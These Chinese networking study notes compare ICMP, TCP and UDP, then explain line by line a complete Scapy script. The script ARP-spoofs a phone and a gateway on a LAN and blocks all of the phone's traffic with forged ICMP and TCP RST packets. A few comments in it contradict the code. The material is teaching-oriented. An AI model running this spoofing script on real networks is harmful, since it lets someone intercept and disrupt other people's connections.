# ONE： ICMP和TCP还有UDP的区别
<img width="1210" height="415" alt="image" src="https://github.com/user-attachments/assets/6b42923c-615c-4a5d-862b-8afbffce8943" />


### 一、核心结论：三者是「IP承载下的平级关系，互斥不包含」
TCP、UDP、ICMP**没有任何包含关系**，它们是**三种不同的、独立被IP协议承载的上层协议**，只是分工不同，且同一时刻一个IP数据报里，只会装其中一种。

### 二、用IP数据报的结构直观验证
IP数据报的固定结构是：
`IP头部 + 数据载荷`

IP头部中有一个**协议号（Protocol）字段**，它的作用就是**明确告诉接收方：IP数据报里的“数据载荷”到底是什么协议**，三者的协议号完全不同，且互斥：
- 协议号 = **6** → 数据载荷 = **TCP报文**（无ICMP、无UDP）
- 协议号 = **17** → 数据载荷 = **UDP报文**（无ICMP、无TCP）
- 协议号 = **1** → 数据载荷 = **ICMP报文**（无TCP、无UDP）

也就是说，一个IP包要么装TCP，要么装UDP，要么装ICMP

### 三、举两个具体封装例子，对比更清楚
1. **TCP的封装链路**
`以太网帧头部 → IP头部（协议号=6）→ TCP头部 + 应用数据 → 以太网帧尾部`
这里面**没有任何ICMP的内容**，TCP只负责给应用层提供可靠传输，和ICMP无关。

2. **ICMP的封装链路（ping命令）**
`以太网帧头部 → IP头部（协议号=1）→ ICMP报文（类型8回显请求+数据）→ 以太网帧尾部`
这里面**没有TCP、没有UDP头部**，ICMP直接依附IP传输，不经过传输层。

### 四、补充一个易混淆点：ICMP会反馈TCP/UDP的故障，但不包含它们
当TCP/UDP的IP包传输出错时（比如目标主机不可达、TTL超时），路由器/目标主机会**生成一个新的ICMP差错报文**，这个新ICMP报文里会携带**出错的原始IP头部+前8字节数据**（方便定位故障），但这是**ICMP主动携带故障信息**，不是TCP/UDP包含ICMP，本质还是两个独立的IP包：
- 包1：IP+TCP（传输出错）
- 包2：IP+ICMP（反馈包1的故障）

### 总结
TCP/UDP是**传输层协议**，负责应用程序间的端到端数据传输；
ICMP是**网络层辅助协议**，负责网络故障反馈和连通性探测；
三者都是IP的“上层载荷”，平级独立、互斥存在
**TCP/UDP报文中绝对不会包含ICMP数据报**。
# TWO ARPcheatAndDrop代码详细解释
### 核心需求解析
你想彻底吃透这份ARP欺骗+流量阻断的代码，我会把代码**拆分成8个核心模块**，从「整体流程→模块功能→逐行解析→底层原理」一步步讲透，每个模块都结合网络基础和实战逻辑，确保你不仅懂“代码怎么写”，更懂“为什么这么写”。

### 先看代码整体运行流程（核心脉络）
先记住这个核心逻辑链，后续拆解都围绕这个流程：
```mermaid
graph TD
    A[配置核心参数] --> B[管理员权限检查]
    B --> C[打印网卡列表核对]
    C --> D[关闭系统流量转发]
    D --> E[启动ARP欺骗线程（双向欺骗）]
    E --> F[启动抓包线程（拦截测试机流量）]
    F --> G{是否按Ctrl+C?}
    G -- 是 --> H[恢复所有网络设置（ARP/转发/混杂模式）]
    G -- 否 --> F[持续拦截流量]
```

---

## 模块1：导入依赖库（代码开头）
### 功能
导入实现ARP欺骗、抓包、网络控制的核心库，是代码运行的基础。
### 代码&逐行解析
```python
from scapy.all import ARP, sendp, Ether, sniff, IP, ICMP, TCP, UDP, IPv6, get_if_hwaddr, conf, get_if_list
import time
import sys
import subprocess
import threading
import ctypes
```
| 库/函数                | 核心作用                                                                 |
|-------------------------|--------------------------------------------------------------------------|
| `scapy.all` 下的组件    | Scapy是核心：<br>- `ARP/Ether`：构造ARP包、二层以太网包<br>- `sendp`：发送二层数据包（ARP包需要二层发送）<br>- `sniff`：抓包<br>- `IP/ICMP/TCP/UDP`：构造三层/四层数据包<br>- `get_if_hwaddr`：获取网卡MAC地址<br>- `conf`：Scapy全局配置（如关闭混杂模式）<br>- `get_if_list`：获取所有网卡名 |
| `time`                  | 控制ARP欺骗包的发送间隔（0.3秒/次）|
| `sys`                   | 处理系统输出（如错误打印）、退出程序                                     |
| `subprocess`            | 执行Windows命令（如`netsh`关闭转发、`arp -d`清空缓存）|
| `threading`             | 启动ARP欺骗线程（和主抓包线程并行运行）|
| `ctypes`                | 调用Windows API检查管理员权限                                           |

### 关键原理
Scapy是“数据包构造/发送/抓包”的神器，能手动构造任意网络包（ARP、ICMP、TCP），这是ARP欺骗的核心工具；Windows的网络配置（如关闭转发）需要通过命令行执行，所以用`subprocess`调用系统命令。

---

## 模块2：核心配置区（代码最上方的变量）
### 功能
定义脚本的核心参数，是整个脚本的“开关”，所有逻辑都围绕这些参数展开。
### 代码&逐行解析
```python
# ========== 核心配置（务必核对！） ==========
TARGET_IP = "192.168.1.223"       # 测试机（手机）IP
TARGET_MAC = "26:3c:ed:cb:c7:5a" # 测试机MAC（冒号分隔，必填对）
GATEWAY_IP = "192.168.1.1"       # 网关/路由器IP
GATEWAY_MAC = "5c:b0:0a:89:73:ad"# 网关MAC（冒号分隔）
IFACE = "WLAN"                   # 你的无线网卡名
ATTACKER_MAC = get_if_hwaddr(IFACE) # 自动获取你的网卡MAC
# ===============================================
```
### 关键细节
1. **MAC地址格式**：必须用`:`分隔（Scapy底层只认这种格式），如果填`-`会导致ARP包发送失败；
2. **ATTACKER_MAC**：`get_if_hwaddr(IFACE)`会自动读取指定网卡的MAC，不用手动填，避免输错；
3. **参数核对优先级**：
   - 先确认`TARGET_IP/MAC`：手机连WiFi后在“WLAN详情”里查；
   - 再确认`GATEWAY_IP/MAC`：路由器后台查，或用`arp -a`查网关的MAC；
   - 最后确认`IFACE`：脚本启动后会打印所有网卡名，必须和列表里的一致（比如不是“WLAN”，而是“Intel(R) Wi-Fi 6 AX200 160MHz”）。

---

## 模块3：管理员权限检查（is_admin函数）
### 功能
Windows下修改网络配置（关闭转发、抓包）必须有管理员权限，这个函数用来检查权限，没权限直接退出。
### 代码&逐行解析
```python
def is_admin():
    """Windows管理员权限检查"""
    try:
        # 调用Windows API：检查当前进程是否有管理员权限
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

# 主函数里的调用逻辑
if not is_admin():
    print("❌ 必须以【管理员身份】运行！右键终端→管理员身份", file=sys.stderr)
    sys.exit(1)
```
### 关键原理
Windows的权限机制：普通用户无法修改网络转发、开启网卡混杂模式，`IsUserAnAdmin()`是系统内置的API，返回`True`表示有管理员权限，否则直接提示并退出。

---

## 模块4：网卡列表核对（get_real_iface_name函数）
### 功能
新手最容易错“网卡名”，这个函数打印所有可用网卡，帮你核对`IFACE`是否正确。
### 代码&逐行解析
```python
def get_real_iface_name():
    """打印所有可用网卡名，帮助你核对"""
    print("📌 你的电脑可用网卡名列表：")
    # get_if_list()返回所有网卡名的列表，遍历打印
    for idx, iface in enumerate(get_if_list()):
        print(f"   {idx+1}. {iface}")
    print(f"⚠️  当前配置的网卡名：{IFACE}，请确认是否在列表中！\n")
```
### 关键细节
- 比如你的电脑无线网卡名是`Intel(R) Wi-Fi 6 AX200 160MHz`，但你填了`WLAN`，脚本会往错误的网卡发ARP包，导致欺骗失败；
- 运行脚本后先看这个列表，把`IFACE`改成列表里的真实名称，是脚本生效的前提。

---

## 模块5：流量转发控制（disable_all_forwarding/restore_forwarding）
### 功能
- `disable_all_forwarding`：关闭Windows的IP转发功能，防止测试机的数据包通过你的主机转发到网关（如果不关闭，测试机还能上网）；
- `restore_forwarding`：脚本结束后恢复转发，避免影响你本机的网络。

### 代码&逐行解析
```python
def disable_all_forwarding():
    """彻底关闭转发（仅临时，停止后会恢复）"""
    print("🔧 临时关闭流量转发...")
    try:
        # 关闭IPv4转发：netsh是Windows网络配置命令
        subprocess.run(["netsh", "interface", "ipv4", "set", "interface", IFACE, "forwarding=disabled"], check=True, creationflags=0x08000000)
        # 关闭IPv6转发
        subprocess.run(["netsh", "interface", "ipv6", "set", "interface", IFACE, "forwarding=disabled"], check=True, creationflags=0x08000000)
        # 关闭Windows的ICS（Internet连接共享），防止自动转发
        subprocess.run(["sc", "config", "SharedAccess", "start=", "disabled"], check=True, creationflags=0x08000000)
        subprocess.run(["net", "stop", "SharedAccess", "/y"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        print("✅ 转发已临时关闭")
    except Exception as e:
        print(f"⚠️  关闭转发失败: {str(e)[:50]}", file=sys.stderr)

def restore_forwarding():
    """恢复自身转发设置"""
    print("🔧 恢复自身网络转发设置...")
    try:
        # 恢复IPv4转发
        subprocess.run(["netsh", "interface", "ipv4", "set", "interface", IFACE, "forwarding=enabled"], check=True, creationflags=0x08000000)
        # 恢复IPv6转发
        subprocess.run(["netsh", "interface", "ipv6", "set", "interface", IFACE, "forwarding=enabled"], check=True, creationflags=0x08000000)
        # 恢复ICS服务
        subprocess.run(["sc", "config", "SharedAccess", "start=", "auto"], check=True, creationflags=0x08000000)
        subprocess.run(["net", "start", "SharedAccess"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        # 恢复防火墙（防止误关）
        subprocess.run(["netsh", "advfirewall", "set", "allprofiles", "state", "on"], check=True, creationflags=0x08000000)
        print("✅ 自身转发设置已恢复")
    except Exception as e:
        print(f"⚠️  恢复转发失败: {str(e)[:50]}", file=sys.stderr)
```
### 关键原理
1. **IP转发**：Windows默认关闭，但如果开启过（比如做过热点），测试机的数据包会通过你的主机转发到网关，导致阻断失败；`netsh`命令直接修改网卡的转发开关；
2. **ICS服务**：Windows的“Internet连接共享”会自动开启转发，必须停止这个服务；
3. **creationflags=0x08000000**：Windows子进程创建标志，避免命令行弹窗，后台执行命令。

---

## 模块6：ARP欺骗核心（arp_spoof_high_freq函数）
### 功能
这是脚本的核心——**双向ARP欺骗**：
- 欺骗测试机：“我（你的主机）是网关”，让测试机把所有包发给你；
- 欺骗网关：“我（你的主机）是测试机”，让网关把给测试机的包发给你；
- 高频发送（0.3秒/次）：覆盖测试机/网关的ARP缓存，防止缓存过期。

### 代码&逐行解析
```python
def arp_spoof_high_freq():
    """高频ARP欺骗（0.3秒/次）- 仅IPv4，稳定无报错"""
    # 第一步：发送ARP广播请求，强制测试机生成对你的ARP条目（解决“未找到ARP项”）
    arp_request = ARP(op=1, pdst=TARGET_IP, hwdst="ff:ff:ff:ff:ff:ff")
    # 用二层广播包发送ARP请求（ff:ff:ff:ff:ff:ff是广播MAC）
    sendp(Ether(dst="ff:ff:ff:ff:ff:ff")/arp_request, iface=IFACE, verbose=0)
    
    # 第二步：构造双向ARP欺骗包
    # 欺骗测试机的包：op=2（ARP响应包），告诉测试机“网关IP的MAC是你的主机MAC”
    spoof_target = ARP(op=1, pdst=TARGET_IP, hwdst=TARGET_MAC, psrc=GATEWAY_IP, hwsrc=ATTACKER_MAC)
    spoof_target_eth = Ether(dst=TARGET_MAC) / spoof_target  # 封装成二层包（必须）
    # 欺骗网关的包：告诉网关“测试机IP的MAC是你的主机MAC”
    spoof_gateway = ARP(op=2, pdst=GATEWAY_IP, hwdst=GATEWAY_MAC, psrc=TARGET_IP, hwsrc=ATTACKER_MAC)
    spoof_gateway_eth = Ether(dst=GATEWAY_MAC) / spoof_gateway

    print(f"🔄 启动IPv4 ARP欺骗（0.3秒/次）...")
    try:
        # 无限循环发送欺骗包，0.3秒/次
        while True:
            sendp(spoof_target_eth, iface=IFACE, verbose=0)  # 发给测试机
            sendp(spoof_gateway_eth, iface=IFACE, verbose=0) # 发给网关
            time.sleep(0.3)  # 控制发送频率，避免占满带宽
    except Exception as e:
        print(f"⚠️ ARP欺骗异常: {str(e)[:50]}", file=sys.stderr)
```
### 关键原理
1. **ARP协议本质**：ARP是“IP→MAC”的映射协议，设备靠ARP缓存表找目标MAC；ARP响应包（op=2）是“无请求的响应”，设备会直接更新缓存（这是ARP欺骗的核心漏洞）；
2. **双向欺骗的必要性**：只欺骗测试机，网关给测试机的包会直接发测试机；只欺骗网关，测试机发的包会直接发网关；必须双向欺骗，才能让所有流量经过你的主机；
3. **sendp vs send**：`sendp`发送二层包（带Ether层），ARP包是二层协议，必须用`sendp`；`send`是发送三层包（IP层），比如ping包。

---

## 模块7：流量阻断核心（handle_all_traffic+辅助函数）
### 功能
抓测试机的所有IPv4流量，通过“发ICMP错误包+TCP RST包”阻断：
- `send_icmp_error_safe`：发ICMP“目标不可达”错误，告诉测试机“这个IP连不上”；
- `send_tcp_rst_safe`：发TCP RST包，强制断开测试机的TCP连接（比如浏览器、微信）；
- `handle_all_traffic`：抓包后的处理逻辑，判断流量方向，调用上面两个函数阻断。

### 代码&逐行解析
#### 7.1 send_icmp_error_safe（ICMP错误包）
```python
def send_icmp_error_safe(packet, error_type=3, error_code=1):
    """修复版ICMP错误包"""
    try:
        # 先判断包是否包含IP和Ether层（避免无效包）
        if IP not in packet or Ether not in packet:
            return False
        # 获取IP包的负载（比如TCP/UDP数据），用于构造错误包
        ip_payload = packet[IP].payload if packet[IP].payload else b""
        # 构造ICMP错误包的IP层：源IP=目标IP（测试机），目的IP=源IP（测试机）
        ip_layer = IP(src=packet[IP].dst, dst=packet[IP].src, ttl=64)
        # 构造ICMP层：type=3（目标不可达），code=1（主机不可达）
        icmp_layer = ICMP(type=error_type, code=error_code) / ip_payload[:8]
        # 封装成二层包：源MAC=测试机MAC，目的MAC=你的主机MAC（反向）
        ether_layer = Ether(src=packet[Ether].dst, dst=packet[Ether].src)
        # 组合所有层，发送错误包
        error_pkt = ether_layer / ip_layer / icmp_layer
        sendp(error_pkt, iface=IFACE, verbose=0)
        return True
    except:
        return False
```
#### 7.2 send_tcp_rst_safe（TCP RST包）
```python
def send_tcp_rst_safe(packet):
    """修复版TCP RST"""
    try:
        # 只处理TCP包
        if IP not in packet or TCP not in packet or Ether not in packet:
            return False
        # 构造IP层：反向（源=目标，目的=源）
        ip_layer = IP(src=packet[IP].dst, dst=packet[IP].src, ttl=64)
        # 构造TCP RST包：flags=0x04（RST标志），seq/ack对应原包（确保能断开）
        tcp_layer = TCP(sport=packet[TCP].dport, dport=packet[TCP].sport, seq=packet[TCP].ack, ack=packet[TCP].seq+1, flags=0x04)
        # 封装二层包
        ether_layer = Ether(src=packet[Ether].dst, dst=packet[Ether].src)
        rst_pkt = ether_layer / ip_layer / tcp_layer
        sendp(rst_pkt, iface=IFACE, verbose=0)
        return True
    except:
        return False
```
#### 7.3 handle_all_traffic（抓包处理逻辑）
```python
def handle_all_traffic(packet):
    """全流量阻断（仅IPv4，拦截测试机所有流量）"""
    # 丢弃IPv6流量（不报错，仅忽略）
    if IPv6 in packet:
        print(f"🚫 丢弃测试机IPv6流量: {packet[IPv6].src} → {packet[IPv6].dst}")
        return
    # 拦截IPv4流量
    if IP in packet:
        # 测试机出站流量（源IP是测试机）
        if packet[IP].src == TARGET_IP:
            send_icmp_error_safe(packet, 3, 1)  # ICMP目标不可达
            if TCP in packet: send_tcp_rst_safe(packet)  # TCP重置
            if UDP in packet: send_icmp_error_safe(packet, 3, 3)  # UDP端口不可达
            print(f"🚫 阻断测试机出站: {packet[IP].src} → {packet[IP].dst}")
        # 测试机入站流量（目的IP是测试机）
        elif packet[IP].dst == TARGET_IP:
            send_icmp_error_safe(packet, 3, 3)
            if TCP in packet: send_tcp_rst_safe(packet)
            print(f"🚫 阻断测试机入站: {packet[IP].src} → {packet[IP].dst}")
```
### 关键原理
1. **ICMP错误包**：type=3（目标不可达）是最常用的阻断方式，测试机收到后会立刻判定“网络不可用”，不会重试；
2. **TCP RST包**：TCP连接的“强制断开指令”，flags=0x04表示RST，只要seq/ack对应正确，测试机的TCP连接会立刻断开；
3. **UDP阻断**：UDP无连接，没有RST包，只能发ICMP type=3 code=3（端口不可达）错误，告诉测试机“这个UDP端口连不上”；
4. **反向构造包**：错误包的源/目的IP/MAC要和原包反向（比如原包是测试机→网关，错误包是网关→测试机），测试机才会认可。

---

## 模块8：恢复网络（restore_arp_and_network函数）
### 功能
脚本结束（按Ctrl+C）后，恢复所有网络设置，避免影响你的主机和测试机：
- 恢复测试机/网关的ARP缓存（发正确的ARP响应包）；
- 关闭网卡混杂模式；
- 恢复流量转发；
- 清空本机ARP缓存。

### 代码&逐行解析
```python
def restore_arp_and_network():
    """停止后：恢复ARP缓存+自身网络"""
    print("\n🛑 停止欺骗，开始恢复网络...")
    # 1. 恢复测试机+网关ARP缓存（发送5次正确ARP包，覆盖错误缓存）
    restore_target = ARP(op=2, pdst=TARGET_IP, hwdst=TARGET_MAC, psrc=GATEWAY_IP, hwsrc=GATEWAY_MAC)
    restore_gateway = ARP(op=2, pdst=GATEWAY_IP, hwdst=GATEWAY_MAC, psrc=TARGET_IP, hwsrc=TARGET_MAC)
    for _ in range(5):  # 发5次，确保覆盖
        sendp(Ether(dst=TARGET_MAC)/restore_target, iface=IFACE, verbose=0)
        sendp(Ether(dst=GATEWAY_MAC)/restore_gateway, iface=IFACE, verbose=0)
        time.sleep(0.3)
    print("✅ ARP缓存已恢复")

    # 2. 关闭网卡混杂模式（抓包时开启，用完要关）
    try:
        conf.iface = IFACE
        conf.promisc = False
        print("✅ 网卡混杂模式已关闭")
    except Exception as e:
        print(f"⚠️  关闭混杂模式失败: {str(e)[:50]}", file=sys.stderr)

    # 3. 恢复自身转发/防火墙/ICS
    restore_forwarding()

    # 4. 清空自身ARP缓存（避免残留错误映射）
    try:
        subprocess.run(["arp", "-d", "*"], check=True, creationflags=0x08000000)
        print("✅ 自身ARP缓存已清空")
    except Exception as e:
        print(f"⚠️  清空ARP缓存失败: {str(e)[:50]}", file=sys.stderr)

    print("\n🎉 所有设置已恢复，网络正常！")
```
### 关键原理
1. **恢复ARP缓存**：发正确的ARP响应包（网关IP→网关MAC，测试机IP→测试机MAC），覆盖测试机/网关的错误缓存；发5次是为了确保缓存被更新；
2. **混杂模式**：`sniff(promisc=True)`会开启网卡混杂模式（能捕获所有经过的包，不只是发给本机的），用完必须关闭，否则会增加网卡负载；
3. **清空本机ARP缓存**：`arp -d *`清空本机的ARP缓存，避免残留测试机/网关的错误映射。

---

## 模块9：主函数（代码最后）
### 功能
整合所有模块，按流程执行：权限检查→打印网卡→关闭转发→启动ARP线程→启动抓包→捕获Ctrl+C恢复网络。
### 代码&逐行解析
```python
if __name__ == "__main__":
    # 权限检查
    if not is_admin():
        print("❌ 必须以【管理员身份】运行！右键终端→管理员身份", file=sys.stderr)
        sys.exit(1)

    # 打印网卡列表，帮助核对
    get_real_iface_name()

    print(f"🔴 启动ARP欺骗脚本（阻断测试机IPv4流量）")
    print(f"📌 测试机: {TARGET_IP}({TARGET_MAC}) | 网关: {GATEWAY_IP}({GATEWAY_MAC}) | 你的MAC: {ATTACKER_MAC}")
    print(f"💡 按Ctrl+C停止，自动恢复网络！\n")

    # 第一步：临时关闭转发
    disable_all_forwarding()

    # 第二步：启动ARP欺骗线程（守护线程，主进程退出则退出）
    arp_thread = threading.Thread(target=arp_spoof_high_freq, daemon=True)
    arp_thread.start()
    time.sleep(1)  # 等待1秒，让欺骗线程先启动

    # 第三步：启动抓包线程（主线程）
    try:
        sniff(
            iface=IFACE,          # 指定抓包网卡
            prn=handle_all_traffic,# 抓包后的处理函数
            store=0,              # 不保存抓的包（节省内存）
            promisc=True,         # 开启混杂模式
            filter=f"ip host {TARGET_IP}"  # 只抓测试机的IPv4流量
        )
    except KeyboardInterrupt:  # 捕获Ctrl+C
        restore_arp_and_network()
    except Exception as e:     # 捕获其他异常
        restore_arp_and_network()
        print(f"❌ 脚本异常: {str(e)[:100]}", file=sys.stderr)
```
### 关键原理
1. **守护线程**：`daemon=True`表示ARP欺骗线程是“守护线程”，主进程（抓包线程）退出时，这个线程也会自动退出，避免残留；
2. **sniff参数**：
   - `store=0`：不保存抓的包，否则抓包久了会占满内存；
   - `filter`：只抓测试机的IPv4流量，减少无关包处理，提升效率；
3. **异常捕获**：不管是按Ctrl+C，还是脚本报错，都会执行`restore_arp_and_network`，确保网络能恢复。

---

### 总结（核心知识点回顾）
1. **ARP欺骗核心**：利用ARP响应包（op=2）无请求更新缓存的漏洞，双向欺骗测试机和网关，让流量经过本机；
2. **流量阻断核心**：关闭转发+发ICMP错误包（全局阻断）+ TCP RST包（精准断开TCP连接）；
3. **脚本安全核心**：所有修改（转发、混杂模式、ARP缓存）在脚本结束后都会恢复，避免影响系统；
4. **新手避坑点**：MAC地址格式（`:`分隔）、网卡名核对、管理员权限、关闭路由器AP隔离。


# THREE srp函数
### 一、先明确核心前提
1. srp() 返回的核心是 (answered, unanswered) 二元组，其中
2. unanswered 仅包含发送的包（sent_pkt）（无响应），结构和 answered 里的 sent_pkt 一致；
3. answered 每个元素是 (sent_pkt, recv_pkt)，其中 sent_pkt 是你发送的原始包，recv_pkt 是对方返回的响应包；
4. recv_pkt包里面包含了ip和mac地址
